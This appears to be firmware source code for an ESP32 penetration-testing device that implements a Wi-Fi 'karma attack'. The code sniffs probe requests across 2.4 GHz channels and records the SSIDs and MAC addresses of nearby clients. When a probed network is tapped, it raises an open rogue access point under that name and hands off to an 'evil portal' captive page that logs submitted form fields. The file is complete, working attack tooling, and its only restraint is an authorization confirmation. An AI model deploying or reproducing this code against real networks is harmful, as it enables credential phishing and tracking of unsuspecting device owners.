// AWOKxDAG — Karma Attack (compiled as part of the sketch; see awok_common.h)
//
// Hybrid port of HaleHound-CYD v3.5.5 `karma_attack.cpp` (MIT, Jesse C. Hale)
// reimplemented on the AxD Wi-Fi promiscuous + captive portal engine:
//   Phase 1 COLLECT: hop 2.4 GHz channels and sniff probe requests, building
//                    an SSID pool with probe counts and probing clients.
//   Phase 2 ATTACK:  tap a probed SSID to stop collection and raise an open
//                    rogue AP with that SSID plus the captive portal, logging
//                    submitted form fields through the existing portal engine.
//
// Active RF testing only; authorized targets / consented participants only.
// Symbols use the karmaAtk / kKarmaAtk prefix to avoid karmawatch.ino collisions.

constexpr int kKarmaAtkMaxSsids = 32;
constexpr int kKarmaAtkMaxSsidLen = 33;
constexpr int kKarmaAtkMaxClients = 64;
constexpr int kKarmaAtkProbeQueueSlots = 16;
constexpr uint32_t kKarmaAtkHopIntervalMs = 500;
constexpr uint32_t kKarmaAtkRedrawMs = 350;

constexpr uint8_t kKarmaAtkHopChannels[] = {1, 6, 11, 2, 3, 4, 5, 7,
                                            8, 9, 10, 12, 13};
constexpr int kKarmaAtkHopChannelCount =
    static_cast<int>(sizeof(kKarmaAtkHopChannels) /
                     sizeof(kKarmaAtkHopChannels[0]));

struct KarmaProbeHit {
  uint8_t mac[6] = {0};
  char ssid[kKarmaAtkMaxSsidLen] = {0};
  int8_t rssi = -127;
};

struct KarmaSsidEntry {
  char ssid[kKarmaAtkMaxSsidLen] = {0};
  uint32_t probes = 0;
  uint8_t lastMac[6] = {0};
  uint32_t lastSeenMs = 0;
};

ToolQueue<KarmaProbeHit, kKarmaAtkProbeQueueSlots> karmaAtkProbeQueue;
KarmaSsidEntry karmaAtkSsids[kKarmaAtkMaxSsids];
int karmaAtkSsidCount = 0;
uint8_t karmaAtkClients[kKarmaAtkMaxClients][6];
int karmaAtkClientCount = 0;
uint32_t karmaAtkTotalProbes = 0;
int karmaAtkHopIndex = 0;
uint32_t karmaAtkLastHopMs = 0;
uint32_t karmaAtkLastDrawMs = 0;

static void karmaAtkProbeCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t* packet =
      static_cast<const wifi_promiscuous_pkt_t*>(buf);
  const uint8_t* payload = packet->payload;
  const int length = packet->rx_ctrl.sig_len;
  if (length < 28) return;
  if ((payload[0] & 0xF0) != 0x40) return;  // probe request subtype

  const uint8_t tag = payload[24];
  const uint8_t tagLen = payload[25];
  if (tag != 0 || tagLen == 0 || tagLen > 32) return;  // skip broadcast probes
  if (length < 26 + tagLen) return;

  const uint8_t* mac = payload + 10;
  if (mac[0] & 0x01) return;  // skip group/broadcast source addresses

  bool printable = true;
  for (int i = 0; i < tagLen; ++i) {
    const uint8_t c = payload[26 + i];
    if (c < 0x20 || c > 0x7E) {
      printable = false;
      break;
    }
  }
  if (!printable) return;

  const uint32_t generation = karmaAtkProbeQueue.generation();
  if (!generation) return;
  KarmaProbeHit hit;
  memcpy(hit.mac, mac, 6);
  memcpy(hit.ssid, payload + 26, tagLen);
  hit.ssid[tagLen] = 0;
  hit.rssi = packet->rx_ctrl.rssi;
  karmaAtkProbeQueue.push(hit, generation);
}

static int karmaAtkSsidIndexOf(const char* ssid) {
  for (int i = 0; i < karmaAtkSsidCount; ++i) {
    if (strcasecmp(karmaAtkSsids[i].ssid, ssid) == 0) return i;
  }
  return -1;
}

static bool karmaAtkClientSeen(const uint8_t* mac) {
  for (int i = 0; i < karmaAtkClientCount; ++i) {
    if (memcmp(karmaAtkClients[i], mac, 6) == 0) return true;
  }
  return false;
}

static void karmaAtkMergeHit(const char* ssid, const uint8_t* mac, int8_t rssi) {
  ++karmaAtkTotalProbes;
  if (!karmaAtkClientSeen(mac) && karmaAtkClientCount < kKarmaAtkMaxClients) {
    memcpy(karmaAtkClients[karmaAtkClientCount++], mac, 6);
  }
  int index = karmaAtkSsidIndexOf(ssid);
  if (index < 0) {
    if (karmaAtkSsidCount >= kKarmaAtkMaxSsids) return;
    index = karmaAtkSsidCount++;
    karmaAtkSsids[index] = KarmaSsidEntry();
    strncpy(karmaAtkSsids[index].ssid, ssid, kKarmaAtkMaxSsidLen - 1);
    Serial.printf("$KARMA,SSID,%s\n", karmaAtkSsids[index].ssid);
  }
  KarmaSsidEntry& entry = karmaAtkSsids[index];
  ++entry.probes;
  memcpy(entry.lastMac, mac, 6);
  entry.lastSeenMs = millis();
  (void)rssi;
}

static void karmaAtkSortSsids() {
  for (int i = 0; i < karmaAtkSsidCount - 1; ++i) {
    for (int j = i + 1; j < karmaAtkSsidCount; ++j) {
      if (karmaAtkSsids[j].probes > karmaAtkSsids[i].probes ||
          (karmaAtkSsids[j].probes == karmaAtkSsids[i].probes &&
           karmaAtkSsids[j].lastSeenMs > karmaAtkSsids[i].lastSeenMs)) {
        KarmaSsidEntry temporary = karmaAtkSsids[i];
        karmaAtkSsids[i] = karmaAtkSsids[j];
        karmaAtkSsids[j] = temporary;
      }
    }
  }
}

void drawKarmaAttack() {
  currentView = View::kKarmaAttack;
  display.fillScreen(kBackground);
  karmaAtkSortSsids();
  String detail = String(karmaAtkTotalProbes) + " probe(s) | " +
                  String(karmaAtkSsidCount) + " SSID(s) | ch " +
                  String(kKarmaAtkHopChannels[karmaAtkHopIndex]);
  detail += reconResultPageLabel(karmaAtkSsidCount);
  drawHeader("KARMA ATTACK", detail);
  const int startIdx = reconResultPage * kMenuPerPage;
  for (int row = 0; row < kMenuPerPage; ++row) {
    const int idx = startIdx + row;
    if (idx >= karmaAtkSsidCount) break;
    char det[48];
    snprintf(det, sizeof(det), "x%lu probes  ...%02X:%02X:%02X  %s",
             static_cast<unsigned long>(karmaAtkSsids[idx].probes),
             karmaAtkSsids[idx].lastMac[3], karmaAtkSsids[idx].lastMac[4],
             karmaAtkSsids[idx].lastMac[5], "tap to spawn AP");
    drawMenuCard(kMenuFirstY + row * kMenuRowPitch,
                 String(karmaAtkSsids[idx].ssid), det, kBad);
  }
  if (karmaAtkSsidCount == 0) {
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(10), scaleY(74));
    display.print("Listening for directed probe requests...");
    display.setCursor(scaleX(10), scaleY(90));
    display.print("Hopping 2.4 GHz channels; no SSIDs yet.");
    display.setTextColor(kForeground, kBackground);
    display.setCursor(scaleX(10), scaleY(116));
    display.printf("Devices: %d   Probes: %lu", karmaAtkClientCount,
                   static_cast<unsigned long>(karmaAtkTotalProbes));
  }
  drawReconResultFooter("Back", nullptr, karmaAtkSsidCount);
}

void startKarmaAttack() {
  if (!confirmActiveTest("Karma Attack")) {
    drawAttacksMenu();
    return;
  }
  if (!stopActiveTools()) return;
  // Karma is Wi-Fi only; releasing BLE leaves headroom for the SoftAP that a
  // tapped SSID will raise.
  if (!ensureWifiStation(true)) return;
  karmaAtkSsidCount = 0;
  karmaAtkClientCount = 0;
  karmaAtkTotalProbes = 0;
  karmaAtkHopIndex = 0;
  reconResultPage = 0;
  karmaAtkLastHopMs = millis();
  karmaAtkLastDrawMs = 0;
  if (!karmaAtkProbeQueue.begin()) {
    showToolMemoryError("Karma Attack");
    return;
  }
  WiFi.disconnect(true, false);
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t filter = {};
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&karmaAtkProbeCallback);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(kKarmaAtkHopChannels[0], WIFI_SECOND_CHAN_NONE);
  signalMonitorActive = false;
  karmaAttackActive = true;
  recordFirmwareAudit("active_test", "karma_collect_start", "success",
                      "probe sniffing started");
  Serial.println("[karma] collection started");
  drawKarmaAttack();
}

void stopKarmaAttack() {
  if (!karmaAttackActive) return;
  karmaAttackActive = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(true, false);
  karmaAtkProbeQueue.release();
  recordFirmwareAudit("active_test", "karma_collect_stop", "stopped",
                      "probes=" + String(karmaAtkTotalProbes) +
                          "; ssids=" + String(karmaAtkSsidCount) +
                          "; clients=" + String(karmaAtkClientCount));
  Serial.printf("[karma] collection stopped; %lu probe(s), %d SSID(s)\n",
                static_cast<unsigned long>(karmaAtkTotalProbes),
                karmaAtkSsidCount);
}

static void karmaAtkLaunchPortal(int index) {
  if (index < 0 || index >= karmaAtkSsidCount) return;
  const String ssid = String(karmaAtkSsids[index].ssid);
  Serial.printf("$KARMA,ATTACK,%s\n", ssid.c_str());
  recordFirmwareAudit("active_test", "karma_attack_start", "success",
                      "ssid=" + ssid + "; probes=" +
                          String(karmaAtkSsids[index].probes));
  karmaAttackActive = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(true, false);
  karmaAtkProbeQueue.release();
  // Hand off to the RHODIUM captive portal engine with the probed SSID.
  beginEvilPortalForSsid(ssid);
}

void updateKarmaAttack() {
  if (!karmaAttackActive || currentView != View::kKarmaAttack) return;
  KarmaProbeHit hit;
  while (karmaAtkProbeQueue.pop(hit)) {
    karmaAtkMergeHit(hit.ssid, hit.mac, hit.rssi);
  }
  const uint32_t now = millis();
  if (now - karmaAtkLastHopMs >= kKarmaAtkHopIntervalMs) {
    karmaAtkLastHopMs = now;
    karmaAtkHopIndex = (karmaAtkHopIndex + 1) % kKarmaAtkHopChannelCount;
    esp_wifi_set_channel(kKarmaAtkHopChannels[karmaAtkHopIndex],
                         WIFI_SECOND_CHAN_NONE);
  }
  if (now - karmaAtkLastDrawMs >= kKarmaAtkRedrawMs) {
    karmaAtkLastDrawMs = now;
    drawKarmaAttack();
  }
}

void handleKarmaAttackTouch(int x, int y) {
  if (y >= kMenuFirstY && y < kFooterTopDesign) {
    const int row = (y - kMenuFirstY) / kMenuRowPitch;
    const int within = (y - kMenuFirstY) - row * kMenuRowPitch;
    const int idx = reconResultPage * kMenuPerPage + row;
    if (row < kMenuPerPage && within < kMenuCardHeight &&
        idx < karmaAtkSsidCount)
      karmaAtkLaunchPortal(idx);
    return;
  }
  if (y < kFooterTopDesign) return;
  const int a = reconResultFooterHit(x, karmaAtkSsidCount, false);
  if (a == 0) {
    stopKarmaAttack();
    drawAttacksMenu();
  } else if (a == 1 || a == 2) {
    drawKarmaAttack();
  } else {
    stopKarmaAttack();
    drawHome();
  }
}
